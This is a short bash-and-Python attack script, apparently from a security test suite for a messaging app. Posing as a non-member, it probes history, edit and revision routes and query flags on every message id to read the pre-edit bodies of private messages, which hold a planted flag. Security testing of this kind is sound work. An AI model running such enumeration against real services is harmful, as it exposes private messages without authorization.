#!/usr/bin/env bash
# ATTACK: read an older revision of a message through an edit-history route.
# RULE:   after an edit only the new body exists; the pre-edit body is gone, and a non-member
#         may not read a private message's body in any form.
# WHY IT MAY WORK: a build that keeps an edit history (to show "edited" or allow undo) often adds
#         a route that returns the old revisions, and that route is easy to leave without the
#         membership check the main message route has. The old revision still holds the pre-edit
#         body (FLAG_PRIV_EDITED).
# HOW:    for every message id, try the revision/history/edits routes and the include-flags on the
#         single-message route, as a stranger. Nothing from populate.sh is used; ids are the
#         integers plus whatever earlier answers revealed.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
scout(t)
for mid in message_ids():
    if not alive(): break
    for suf in ("/history", "/edits", "/revisions", "/versions"):
        get(f"/api/messages/{mid}{suf}", t)
    for q in ("?include_history=1", "?include_edits=1", "?revisions=1", "?version=all"):
        get(f"/api/messages/{mid}{q}", t)
PY
